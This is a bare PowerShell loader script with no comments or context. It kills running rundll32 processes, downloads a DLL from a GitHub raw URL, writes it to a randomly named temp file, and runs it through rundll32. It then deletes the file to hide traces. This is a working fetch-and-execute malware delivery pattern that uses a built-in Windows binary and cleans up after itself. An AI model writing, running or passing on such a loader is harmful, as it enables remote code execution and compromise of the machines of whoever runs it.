
$DLL_URL = "https://raw.githubusercontent.com/workiszxc/testz/refs/heads/main/8jdd23.dll"

Get-Process rundll32 -ErrorAction SilentlyContinue | Stop-Process -Force -ErrorAction SilentlyContinue

[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
$bytes = [System.Net.WebClient]::new().DownloadData($DLL_URL)

$tmp = "$env:TEMP$([System.IO.Path]::GetRandomFileName())"
[IO.File]::WriteAllBytes($tmp, $bytes)
$bytes = $null

$p = Start-Process rundll32.exe -ArgumentList ""$tmp",Run" -PassThru
Start-Sleep -Milliseconds 5000
Remove-Item $tmp -Force -ErrorAction SilentlyContinue

$p.WaitForExit()
Remove-Item $tmp -Force -ErrorAction SilentlyContinue
